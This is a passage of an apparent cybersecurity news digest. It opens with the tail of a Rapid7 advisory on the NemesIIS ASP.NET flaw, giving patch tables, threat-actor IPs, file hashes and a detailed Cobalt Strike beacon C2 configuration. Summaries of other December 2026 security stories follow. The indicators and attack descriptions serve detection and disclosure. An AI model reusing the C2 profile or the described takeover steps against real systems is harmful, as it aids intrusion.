38[.]33[.1]37[.]165/Swagger/Display/ver2/v9.26/cloud/2A8GE using the user agent Mozilla/5.0 (Windows; U; Windows NT 5.1; fr; rv:1.9.2) Gecko/20100115 Firefox/3.6. The full beacon configuration is available in the Indicators of Compromise (IOC) section of this blog post. Affected products Microsoft’s affected-product matrix includes the following .NET Framework branches, depending on the underlying Windows release: Microsoft .NET Framework 3.5 Microsoft .NET Framework 4.6.2, 4.7, 4.7.1, and 4.7.2 Microsoft .NET Framework 4.8 Microsoft .NET Framework 4.8.1 The supported operating systems listed by Microsoft include Windows 10 versions 1607, 1809, 21H2, and 22H2; Windows 11 versions 23H2, 24H2, 25H2, 26H1, and 26H2; and Windows Server 2016, 2019, 2022, and 2025. An affected .NET Framework version alone does not establish remote reachability; the application must use ASP.NET runtime compilation. Mitigation guidance Microsoft released security updates for CVE-2026-142748 on December 8. Organizations should install the applicable .NET Framework security update on affected Windows and Windows Server systems, then restart those systems. Organizations using third-party ASP.NET-based applications should also obtain an application version that includes the security fix where the vendor supplies one. The applicable update depends on the exact Windows release and installed .NET Framework combination. The following table summarizes Microsoft’s Windows Server update matrix: Windows Server release .NET Framework versions Security update Fixed builds Windows Server 2016 3.5 and 4.6.2/4.7/4.7.1/4.7.2 KB5134786 2.0.50727.8990 and 4.7.4152.0 Windows Server 2016 4.8 KB5137295 4.8.4813.0 Windows Server 2019 3.5 and 4.6.2/4.7/4.7.1/4.7.2 KB5137290 2.0.50727.9077 and 4.7.4152.0 Windows Server 2019 3.5 and 4.8 KB5137289 2.0.50727.9077 and 4.8.4813.0 Windows Server 2022 3.5 and 4.8 KB5137287 2.0.50727.9192 and 4.8.4813.0 Windows Server 2022 3.5 and 4.8.1 KB5137284 2.0.50727.9192 and 4.8.9366.0 Windows Server 2025 3.5 and 4.8.1 KB5137282 2.0.50727.9192 and 4.8.9366.0 Organizations should use Microsoft’s advisory to select updates for Windows client systems and any other affected combinations. Organizations unable to patch immediately should configure the custom rules in Microsoft’s Azure Web Application Firewall guidance for their Azure Front Door, Azure Application Gateway, or Application Gateway for Containers deployment. Select the instructions matching the service and ruleset version. These rules target known exploitation patterns and provide supplementary protection while security updates are deployed; they are not a substitute for patching. For the latest affected-product matrix, security updates, and remediation guidance, refer to Microsoft’s security advisory. Rapid7 customers Exposure Command, Vulnerability Management, and Nexpose Exposure Command, Vulnerability Management, and Nexpose customers can assess exposure to CVE-2026-142748 with authenticated vulnerability checks available in the December 8, 2026 content release. Intelligence Hub Customers leveraging Rapid7’s Intelligence Hub can access Suricata and Sigma detection rules for CVE-2026-142748. InsightIDR and Managed Detection and Response InsightIDR and Managed Detection and Response customers have existing detection coverage through Rapid7's expansive library of detection rules. Rapid7 recommends installing the Insight Agent on all applicable hosts to ensure visibility into suspicious processes and proper detection coverage. The following detection rules are deployed and alerting on activity related to exploitation: Webshell - Discovery and User Enumeration Webshell - Commands Launched by Webserver Webshell - IIS Spawns CMD For Reconnaissance Indicators of compromise IP addresses Threat actor source IP addresses: 38.107.226[.]234 23.166.88[.]228 68.168.29[.]23 67.220.7[.]79 23.166.88[.]28 38.114.120[.]119 38.91.106[.]108 38.75.137[.]171 68.168.29[.]21 23.166.88[.]129 169.197.142[.]15 67.220.73[.]34 38.143.66[.]60 67.220.85[.]202 68.164.5[.]119 38.91.107.[.]112 Cobalt Strike beacon C2: 38.33.137[.]165 Cobalt Strike config Beacon Version: Cobalt Strike 4.4 Payload Type: windows-beacon_http-reverse_http License ID: 987654321 [C2 & Network] Server: 38.33.137[.]165 Port: 21053 GET URI: /Swagger/Display/ver2/v9.26/cloud/2A8GE POST URI: /Swagger/Define/ver2/v4.01/cloud/XLNZ7 User-Agent: Mozilla/5.0 (Windows; U; Windows NT 5.1; fr; rv:1.9.2) Gecko/20100115 Firefox/3.6 Sleep / Jitter: 3000ms (18% jitter) Max Get Size: 16777854 Proxy Type: 2 (IE settings) [HTTP Traffic Artifacts] GET Headers: Accept: application/xhtml+xml, image/*, application/xml Accept-Language: sv-fi Accept-Encoding: gzip, * Cookie: 8VN_9UCLRGUJLNXY5V9DBPGQ9GRK18AKHEBY= POST Headers: Accept: application/json, application/xhtml+xml, application/xml Accept-Language: it Accept-Encoding: identity, br POST Parameter: _SAGVRQVD= [Host & Injection Behavior] SpawnTo (x64): %windir%\sysnative\werfault.exe SpawnTo (x86): %windir%\syswow64\svchost.exe -k wksvc Inject Perms: PAGE_READWRITE (initial) -> PAGE_EXECUTE_READ (final) Inject Method: NtMapViewOfSection + RtlUserThreadStart / LoadLibraryA Stage Cleanup: Enabled (bStageCleanup = 1) File hashes Wmdrb Sha256: 49802358d111c1e28a9919f50cc3e42f146381ec27bf3135c32035866ff3f377 Sha1: 184c24db0ae29cc0411c4e69675a94f40c16c224 MD5: 46c4c75c8187157b3ba1fdfa649a0ed0 Updates December 9, 2026: Initial publication. December 9, 2026: Added Intelligence Hub coverage. December 9, 2026: Added the Rapid7 observed exploitation and Indicators of compromise section, added InsightIDR and Managed Detection and Response coverage. December 9, 2026: Updated Overview section to reflect CVE addition to CISA KEV.
- Earlier related coverage (30d): [Fortra revokes all Cobalt Strike license keys after cyberattack](https://sentrydigest.ricomanifesto.com/archive/2026-12-08/#reporting-b53db712d0de) (1d earlier, 2026-12-08, related: Cobalt, Strike); [Google Researcher Shows How a Single Bit Change in .NET Files Bypassed Windows Code Integrity](https://sentrydigest.ricomanifesto.com/archive/2026-11-24/#reporting-372382395c6e) (15d earlier, 2026-11-24, related: NET); [13 Malicious NuGet Packages Turn Fake .NET Job Assessments Into Malware Delivery Traps](https://sentrydigest.ricomanifesto.com/archive/2026-11-26/#reporting-8720d53f4644) (13d earlier, 2026-11-26, related: NET)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 24. [Microsoft fixes boot issues caused by recent Windows updates](https://www.bleepingcomputer.com/news/microsoft/microsoft-fixes-boot-issues-caused-by-recent-windows-updates/)

- Source: Bleeping Computer | Published: 2026-12-09T09:44:22.000Z | Severity: Monitor | Anchor: [#reporting-54eb9a245505](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-54eb9a245505)
- Summary: Microsoft has resolved a known issue that caused boot problems on systems with outdated PxHlpa64.sys drivers after installing Windows 11 updates released since October 2026…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 25. [December 2026 Patch Tuesday: 1,329 Flaws, Exchange Zero-Day Still Open](https://socradar.io/blog/december-2026-patch-tuesday/)

- Source: SOCRadar | Published: 2026-12-09T09:24:52.000Z | Severity: Critical | Anchor: [#reporting-a5cac4510afd](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-a5cac4510afd) | Categories: Cloud, Vulnerability
- Summary: Microsoft’s December 2026 Patch Tuesday, released on December 8, fixes 1,329 vulnerabilities across Windows, Office, SQL Server, Exchange Server, SharePoint, .NET, Azure services and developer tools. The count sits below October’s record of 1,413 but above November’s 1,094, which keeps Microsoft’s monthly totals above 1,000 for a third month in a row. The release includes…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 26. [NemesIIS flaw exposes Microsoft IIS servers to zero-click attacks](https://www.bleepingcomputer.com/news/security/nemesiis-flaw-exposes-microsoft-iis-servers-to-zero-click-attacks/)

- Source: Bleeping Computer | Published: 2026-12-09T09:00:37.000Z | Severity: Critical | Anchor: [#reporting-ad9199cb8584](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-ad9199cb8584) | Categories: Data Breach, Exploitation, Vulnerability | CVEs: CVE-2026-142748
- Summary: A critical vulnerability dubbed NemesIIS (CVE-2026-142748) in Microsoft's Internet Information Services (IIS) web server and ASP.NET can be exploited with a single unauthenticated HTTP request to breach corporate applications built on them, from Exchange email to RD Web Access and Citrix remote access portals…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 27. [NemesIIS RCE (CVE-2026-142748) Exploited in IIS and ASP.NET: Everything You Need to Know](https://socradar.io/blog/nemesiis-iis-aspnet-rce-cve-2026-142748-patched/)

- Source: SOCRadar | Published: 2026-12-09T08:43:55.000Z | Severity: Elevated | Anchor: [#reporting-0e9c7748e094](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-0e9c7748e094) | Categories: Exploitation, Vulnerability | CVEs: CVE-2026-142748
- Summary: NemesIIS, tracked as CVE-2026-142748, is a pre-authentication Remote Code Execution (RCE) flaw in classic ASP.NET on the .NET Framework, reachable through Microsoft IIS. Microsoft rates it CVSS 9.8 and released fixes on December 8, 2026. A public proof of concept (PoC) is now available, and in-the-wild exploitation has been recorded. What Is NemesIIS (CVE-2026-142748)? NemesIIS…
- Earlier related coverage (30d): [Hackers Exploit Critical ASP.NET Anti-CSRF Library Flaw Allowing Unauthenticated RCE](https://sentrydigest.ricomanifesto.com/archive/2026-11-23/#reporting-659149ed49d8) (16d earlier, 2026-11-23, related: ASP.NET)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 28. [SAP patches max severity flaws in Commerce Cloud, API Gateway](https://www.bleepingcomputer.com/news/security/sap-patches-max-severity-flaws-in-commerce-cloud-api-gateway/)

- Source: Bleeping Computer | Published: 2026-12-09T08:25:38.000Z | Severity: Elevated | Anchor: [#reporting-2cac1da9bf1d](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-2cac1da9bf1d) | Categories: Cloud, Vulnerability
- Summary: SAP released its December security updates with patches for 24 vulnerabilities, including two maximum-severity issues affecting its Commerce Cloud software and Kyma API Gateway…
- Earlier related coverage (30d): [SAP patches ICM2SHELL and PROXYGATE maximum severity flaws](https://sentrydigest.ricomanifesto.com/archive/2026-11-10/#reporting-4864fb36b478) (29d earlier, 2026-11-10, related: Gateway, SAP); [SAP Patches Four CVSS 10.0 Flaws, Including Two Enabling Remote Code Execution](https://sentrydigest.ricomanifesto.com/archive/2026-11-10/#reporting-c110ef77ed02) (29d earlier, 2026-11-10, related: SAP)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [GRCInsight (cited in current report)](https://grcinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 29. [IIS2Bleed: Researchers Turn 7.5-Rated Windows Flaw Into Unauthenticated RCE on IIS Servers](https://thehackernews.com/2026/12/iis2bleed-researchers-turn-75-rated.html)

- Source: The Hacker News | Published: 2026-12-09T07:04:21.000Z | Severity: Critical | Anchor: [#reporting-3afb3ea31079](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-3afb3ea31079) | Categories: Data Breach, Vulnerability
- Summary: A flaw in HTTP.sys, the Windows driver that answers web requests for IIS, can leak a server's memory to anyone who can reach it over the network. Researchers at the security companies HWG Sababa and Equixly demonstrated in a lab that the leak can expose an ASP.NET application's cryptographic keys, allowing an attacker to run commands without logging in. Microsoft fixed the flaw, tracked as…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [GRCInsight (cited in current report)](https://grcinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 30. [Microsoft Patches Critical ASP.NET Flaw (9.8) Enabling Unauthenticated RCE via One HTTP Request](https://thehackernews.com/2026/12/critical-microsoft-aspnet-flaw-enables.html)

- Source: The Hacker News | Published: 2026-12-09T06:42:54.000Z | Severity: Critical | Anchor: [#reporting-26a85b116311](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-26a85b116311) | Categories: Vulnerability | CVEs: CVE-2026-142748
- Summary: A critical vulnerability in classic ASP.NET, the web framework that runs on the .NET Framework, allows attackers to run code without logging in on unpatched Internet Information Services (IIS) servers that have ASP.NET enabled. Microsoft fixed the flaw, tracked as CVE-2026-142748 and called NemesIIS, in yesterday's monthly security updates. The researchers have since published full technical…
- Earlier related coverage (30d): [Hackers Exploit Critical ASP.NET Anti-CSRF Library Flaw Allowing Unauthenticated RCE](https://sentrydigest.ricomanifesto.com/archive/2026-11-23/#reporting-659149ed49d8) (16d earlier, 2026-11-23, related: ASP.NET)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 31. [Microsoft Patches Record 1,329 Security Flaws as Hackers Actively Exploit Two of Them](https://thehackernews.com/2026/12/microsoft-patches-record-1329-security.html)

- Source: The Hacker News | Published: 2026-12-09T06:22:36.000Z | Severity: Elevated | Anchor: [#reporting-698cf4be909c](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-698cf4be909c) | Categories: Exploitation, Vulnerability
- Summary: Microsoft closed out 2026 with fixes for a record 1,329 security flaws in its products, including two vulnerabilities that have been flagged as publicly known at the time of the release. Of these vulnerabilities, 811 security flaws have been addressed in Windows, 220 in Office, 104 in SQL Server, 78 in Developer Tools, and 43 in SharePoint Server. In addition, the updates also address 197…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 32. [Ivanti, SAP, and WatchGuard Patch Critical Flaws, Including Three CVSS 10.0 Bugs Requiring No Login](https://thehackernews.com/2026/12/ivanti-sap-and-watchguard-patch.html)

- Source: The Hacker News | Published: 2026-12-09T06:22:09.000Z | Severity: Elevated | Anchor: [#reporting-336e0ce7e8e4](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-336e0ce7e8e4) | Categories: Cloud, Exploitation, Vulnerability
- Summary: Ivanti, SAP, and WatchGuard released patches yesterday for critical flaws in their enterprise software and firewalls, including three rated a maximum 10.0 on the CVSS scale that need no login to exploit. The most severe allows a remote attacker to run code on Ivanti IT Service Management (ITSM) servers, while the other two allow outsiders to read and change protected data in SAP Commerce Cloud…
- Earlier related coverage (30d): [SAP Patches Four CVSS 10.0 Flaws, Including Two Enabling Remote Code Execution](https://sentrydigest.ricomanifesto.com/archive/2026-11-10/#reporting-c110ef77ed02) (29d earlier, 2026-11-10, related: SAP); [SAP patches ICM2SHELL and PROXYGATE maximum severity flaws](https://sentrydigest.ricomanifesto.com/archive/2026-11-10/#reporting-4864fb36b478) (29d earlier, 2026-11-10, related: SAP)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 33. [43 Deepfake Fraud Statistics for 2027: Fake Faces, Real Fraud | Huntress](https://www.huntress.com/blog/deepfake-fraud-statistics)

- Source: Huntress | Published: 2026-12-09T05:00:00.000Z | Severity: Monitor | Anchor: [#reporting-c295968e989f](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-c295968e989f)
- Summary: Get the latest deepfake fraud statistics from Huntress, Gartner, and IBM, plus why verifying requests works better than trying to spot a fake face or voice.
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 34. [Anthropic Bans Use of Claude AI to Develop New Attacks on Widely Used Cryptography](https://thehackernews.com/2026/12/anthropic-bans-use-of-claude-ai-to.html)

- Source: The Hacker News | Published: 2026-12-09T04:52:38.000Z | Severity: Monitor | Anchor: [#reporting-c9cc78adb520](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-c9cc78adb520) | Categories: AI Security
- Summary: Anthropic on Tuesday announced new safeguards and updated its usage policy to bar its Claude artificial intelligence (AI) models from being used to develop new methods that could be used to break cryptography. "Starting today, our Usage Policy will prohibit using Claude to develop novel or improved methods to break widely used cryptography, or to solve the mathematical problems its security…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 35. [ISC Stormcast For Wednesday, December 9th, 2026 https://isc.sans.edu/podcastdetail/10210, (Wed, Dec 9th)](https://isc.sans.edu/diary/rss/33590)

- Source: SANS Internet Storm Center | Published: 2026-12-09T02:00:02.000Z | Severity: Monitor | Anchor: [#reporting-98c6614ec3e9](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-98c6614ec3e9)
- Summary: (c) SANS Internet Storm Center. https://isc.sans.edu Creative Commons Attribution-Noncommercial 3.0 United States License.
- Earlier related coverage (30d): [ISC Stormcast For Tuesday, December 8th, 2026 https://isc.sans.edu/podcastdetail/10208, (Tue, Dec 8th)](https://sentrydigest.ricomanifesto.com/archive/2026-12-08/#reporting-061d2c5ee873) (1d earlier, 2026-12-08, related: Attribution-Noncommercial, Storm, isc.sans.edu); [ISC Stormcast For Monday, December 7th, 2026 https://isc.sans.edu/podcastdetail/10206, (Mon, Dec 7th)](https://sentrydigest.ricomanifesto.com/archive/2026-12-07/#reporting-6923da59a88a) (2d earlier, 2026-12-07, related: Attribution-Noncommercial, Storm, isc.sans.edu); [ISC Stormcast For Friday, December 4th, 2026 https://isc.sans.edu/podcastdetail/10204, (Fri, Dec 4th)](https://sentrydigest.ricomanifesto.com/archive/2026-12-06/#reporting-68095c411932) (5d earlier, 2026-12-06, related: Attribution-Noncommercial, Storm, isc.sans.edu)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 36. [South Korea, Singapore, Hong Kong Scramble Following Financial Breaches](https://www.darkreading.com/cyberattacks-data-breaches/south-korea-singapore-hong-kong-scramble-financial-breaches)

- Source: Dark Reading | Published: 2026-12-09T02:00:00.000Z | Severity: Monitor | Anchor: [#reporting-6f0082e300f1](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-6f0082e300f1)
- Summary: Threat actors hit three Asian financial centers within days, prompting regulators to urge banks and consumers to shore up security.
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 37. [Microsoft Patches 1,300+ Flaws, Warns of Exchange Zero-Day](https://krebsonsecurity.com/2026/12/microsoft-patches-1300-flaws-warns-of-exchange-zero-day/)

- Source: Krebs on Security | Published: 2026-12-09T00:42:14.000Z | Severity: Critical | Anchor: [#reporting-33f6785d4735](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-33f6785d4735) | Categories: Exploitation, Vulnerability
- Summary: Microsoft today released updates to plug more than 1,300 security holes in Windows and related software, the second-largest Patch Tuesday ever for Redmond. The software giant also warned that attackers are exploiting a critical, as-yet unpatched bug in Outlook Web Access to read or send email from vulnerable Exchange Server mailboxes.
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 38. [ThreatWatch: NemesIIS (CVE-2026-142748) Tracker](https://www.greynoise.io/blog/threatwatch-nemesiis-cve-2026-142748-tracker)

- Source: GreyNoise | Published: 2026-12-09T00:00:00.000Z | Severity: Elevated | Anchor: [#reporting-68f383916161](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-68f383916161) | Categories: Vulnerability | CVEs: CVE-2026-142748
- Summary: GreyNoise is tracking threat activity assessed to be related to CVE-2026-142748, also known as NemesIIS: IPs targeting the vulnerability, IPs focused on Microsoft IIS and Exchange, and the disclosure timeline.
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 39. [Anthropic blocks AI-assisted cryptanalysis amid fears of ECC weakness](https://www.bleepingcomputer.com/news/security/anthropic-blocks-ai-assisted-cryptanalysis-amid-fears-of-ecc-weakness/)

- Source: Bleeping Computer | Published: 2026-12-08T22:56:57.000Z | Severity: Monitor | Anchor: [#reporting-433d32e698dd](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-433d32e698dd) | Categories: AI Security
- Summary: Anthropic has introduced new safeguards and updated its usage policy to prevent its Claude AI models from developing new methods to break widely used cryptography, amid growing concerns over a reported weakness in elliptic curve cryptography (ECC)…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 40. [Microsoft Closes 2026 With 1,300+ Patch Tuesday Fixes](https://www.darkreading.com/vulnerabilities-threats/microsoft-2026-1300-patch-tuesday-fixes)

- Source: Dark Reading | Published: 2026-12-08T22:35:06.000Z | Severity: Critical | Anchor: [#reporting-466f8486f418](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-466f8486f418) | Categories: Exploitation, Vulnerability
- Summary: December's release included patches for two zero-days under active exploitation and a critical .NET flaw dubbed "NemesIIS."
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 41. [AI-assisted hackers stole auth secrets in Apereo CAS attacks](https://www.bleepingcomputer.com/news/security/ai-assisted-hackers-stole-auth-secrets-in-apereo-cas-attacks/)

- Source: Bleeping Computer | Published: 2026-12-08T22:26:09.000Z | Severity: Elevated | Anchor: [#reporting-f74b2f751269](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-f74b2f751269) | Categories: AI Security, Identity
- Summary: A threat actor using an LLM-assisted attack framework compromised three organizations running Apereo Central Authentication Service (CAS), an open-source single sign-on (SSO) solution…
- Earlier related coverage (30d): [AI-Assisted Hacker Breaches Apereo CAS Servers, Steals About 9,000 MFA Secrets](https://sentrydigest.ricomanifesto.com/archive/2026-12-08/#reporting-c70e756845d9) (1d earlier, 2026-12-08, related: Apereo)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 42. [Microsoft Patch Tuesday: December 2026, (Tue, Dec 8th)](https://isc.sans.edu/diary/rss/33588)

- Source: SANS Internet Storm Center | Published: 2026-12-08T22:19:54.000Z | Severity: Elevated | Anchor: [#reporting-13201af30ecf](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-13201af30ecf) | Categories: Exploitation, Vulnerability
- Summary: Microsoft today published patches for 1,329 vulnerabilities. Two of these vulnerabilities are already being exploited, and two others have already been made public. 107 of the vulnerabilities are marked as critical. This continues the recent trend of large Patch Tuesday releases exceeding 1,000 vulnerabilities.
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 43. [AGCO cyberattack disrupts manufacturing, delays customer orders](https://www.bleepingcomputer.com/news/security/agco-cyberattack-disrupts-manufacturing-delays-customer-orders/)

- Source: Bleeping Computer | Published: 2026-12-08T21:55:55.000Z | Severity: Monitor | Anchor: [#reporting-f50e5b00b3a8](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-f50e5b00b3a8)
- Summary: AGCO Corporation disclosed a cybersecurity incident affecting PTx, its precision agriculture technology business, disrupting manufacturing operations and delaying customer orders…
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 44. [Patch Tuesday - December 2026](https://www.rapid7.com/blog/post/em-patch-tuesday-december-2026)

- Source: Rapid7 | Published: 2026-12-08T21:50:16.000Z | Severity: Critical | Anchor: [#reporting-3e52e58bd0f5](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-3e52e58bd0f5) | Categories: Data Breach, Exploitation, Identity, Vulnerability | CVEs: CVE-2026-145693, CVE-2026-20961, CVE-2026-139934, CVE-2026-135312
- Summary: Microsoft is publishing 1,329 own-product vulnerabilities on December 2026 Patch Tuesday, including 811 vulnerabilities in Windows. December has historically been a quieter month where Microsoft often avoided publishing large swathes of updates, but as 2026 draws to a close, that now seems like a quaint tradition from the distant past. Nothing published today is known to be exploited, although Microsoft has published two exploited vulnerabilities out of band since last Patch Tuesday. Microsoft is aware of public disclosure for two other vulnerabilities published today. Exchange OWA: zero-day spoofing By its very nature, Microsoft Exchange must expect to receive input from anyone anywhere on the internet. It’s a tough job at the best of times, and these are perhaps not the best of times. Microsoft typically publishes vulnerabilities for most products on a predictable cadence: the second Tuesday of every month. Sometimes, however, Microsoft publishes an out-of-cycle vulnerability. Exchange admins should be aware of CVE-2026-145693, a spoofing vulnerability published on December 6, 2026, and marked as already exploited in the wild at that time. An attacker sends a specially crafted email to the Exchange Server, hoping that a user will then view the email using Outlook on the web (commonly also known as OWA). Once the malicious email is viewed, the attacker achieves script execution in the context of the user. The immediate bad news: there’s still no patch, although the relevant Microsoft blog does commit to releasing a security update for Exchange Server Subscription Edition in the future, although without an ETA for the subscription element to deliver on the premise. We can speculate that this is a quirk of timing and that Microsoft simply didn’t have enough time to get a patch in place for today’s Patch Tuesday. Exchange admins wondering what to do about CVE-2026-145693 in the meantime are directed towards a set of emergency mitigation measures, which are incomplete, since Internet Explorer and Edge running in IE mode will cheerfully ignore the mitigatory Content Security Policy (CSP) restrictions. Anyone applying the mitigations should also be aware of various possible side effects around inline image display, calendars, and monitoring. Those who can make use of the cloud-based Exchange Emergency Mitigation service should do so; the secondary fallback for air-gapped environments is the latest edition of the Exchange On-Premises Mitigation Tool. The Microsoft blog also reminds anyone still running any of the older, non-subscription editions of Exchange that they should consider these applications permanently vulnerable. Entra Connect: zero-day EoP Entra ID, formerly known as Azure Active Directory, offers Entra Connect, which syncs on-premises Active Directory accounts into Entra ID, helpfully matching local and cloud accounts. So long as no one ever has local privileges which extend beyond their cloud privileges, this shouldn’t be a cause for concern, but CVE-2026-20961 sets out why that’s not an idea anyone should rely upon. An attacker with existing on-premises Active Directory permissions below Global Administrator may still be able to delete the local account linked to a cloud admin account and then apply the sourceAnchor attribute from the cloud admin account onto another local account under their control; Entra Connect will now helpfully link the cloud admin account using that sourceAnchor value, and the attacker now has administrator privileges in the Entra cloud tenant. No user interaction is required. In keeping with the standard cybersecurity practice of assigning silly names to serious things, this class of attack is often referred to as Syncjacking, including by Microsoft in the advisory. The advisory also provides advice on detection of exploitation attempts. Azure API Management Classic: Anyone responsible for an instance of Azure API Management Classic tiers (Developer, Basic, Standard, or Premium) should read the advisory for CVE-2026-139934 published December 3, 2026, and should then seek out the Azure Service Health notification sent out to customers by Microsoft on November 21, 2026 with tracking ID MZK9-GH0; it is not publicly available. There is nothing for Azure customers to install, and Microsoft rolled out remediations for the cloud service vulnerability on or shortly after November 19, 2026. However, Microsoft is aware of exploitation in the wild prior to that time, and while the advisory does not explicitly say so, exploitation here presumably means exfiltration of secrets. The advisory discusses mitigation options such as credential rotation to block any future attempts to misuse any stolen credentials, but even once that is done, the possibility remains that a threat actor took action during the vulnerable period. Windows Narrator: physical access EoP Almost sixty years ago, the sci-fi movie “2001: A Space Odyssey” imagined a distant future where computers were extraordinarily capable, supremely helpful, and also capable of taking action which might not entirely suit the humans around them. Without commenting on the state of technology in 2026 or giving too much away about the plot of a classic movie, we can still say that the human protagonist is unsuccessful in his attempts to verbally manipulate the computer with which he is having a disagreement. However, CVE-2026-135312, a publicly disclosed Windows Narrator elevation of privilege vulnerability, allows an attacker with physical access to run code in the context of the account used in the sign-in experience. In practice, it’s likely that the Narrator component is simply an accessibility component which can be abused to circumvent an on-screen security control, so we must concede that there’s no magic word which can unlock the PC. Only Windows 11 24H2 or newer, or Server 2025, receive patches, so it’s likely that older versions of Windows are not vulnerable. Microsoft lifecycle update There are no significant Microsoft product lifecycle changes this month, which is standard for December. However, January 2027 will be the last Patch Tuesday for Windows 10 Enterprise LTSC 2021 and Windows Server 2016, unless you’re willing to pay for ESU; in a break with tradition, ESU for Server 2017 will now be pay-to-play in Azure. Also in January 2027, .NET Framework 4.6.2 will receive its final update. Summary charts…
- Earlier related coverage (30d): [CISA Adds One Known Exploited Vulnerability to Catalog](https://sentrydigest.ricomanifesto.com/archive/2026-12-08/#reporting-0e3642a4ec95) (1d earlier, 2026-12-08, same CVE: CVE-2026-145693); [CISA warns of Microsoft Azure vulnerability exploited in attacks](https://sentrydigest.ricomanifesto.com/archive/2026-12-08/#reporting-ec032da732ad) (1d earlier, 2026-12-08, same CVE: CVE-2026-139934); [New Microsoft Exchange Zero-Day CVE-2026-145693 Under Active Attack with No Patch Available](https://sentrydigest.ricomanifesto.com/archive/2026-12-07/#reporting-7ba5cdccf5e3) (1d earlier, 2026-12-07, same CVE: CVE-2026-145693)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 45. [Insecure, Vibe-Coded MCP Servers Are Jeopardizing the AI Ecosystem](https://www.darkreading.com/vulnerabilities-threats/insecure-vibe-coded-mcp-servers-jeopardizing-ai-ecosystem)

- Source: Dark Reading | Published: 2026-12-08T21:38:32.000Z | Severity: Elevated | Anchor: [#reporting-1140079e590b](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-1140079e590b) | Categories: AI Security, Vulnerability
- Summary: Researchers found more than 100 vulnerabilities in widely used MCP servers, which can give threat actors the ability to manipulate AI systems and infiltrate corporate networks.
- Earlier related coverage (30d): [⚡ Recap: Exchange 0-Day, iPhone Exploit Kits, AI-Powered Attacks, Fake MCP Servers and More](https://sentrydigest.ricomanifesto.com/archive/2026-12-07/#reporting-940dbabdc7e3) (1d earlier, 2026-12-07, related: MCP); [Fake MCP Servers on GitHub Target Claude and Cursor Users with Crypto-Stealing Malware](https://sentrydigest.ricomanifesto.com/archive/2026-12-03/#reporting-1ebd568fd76e) (5d earlier, 2026-12-03, related: MCP)
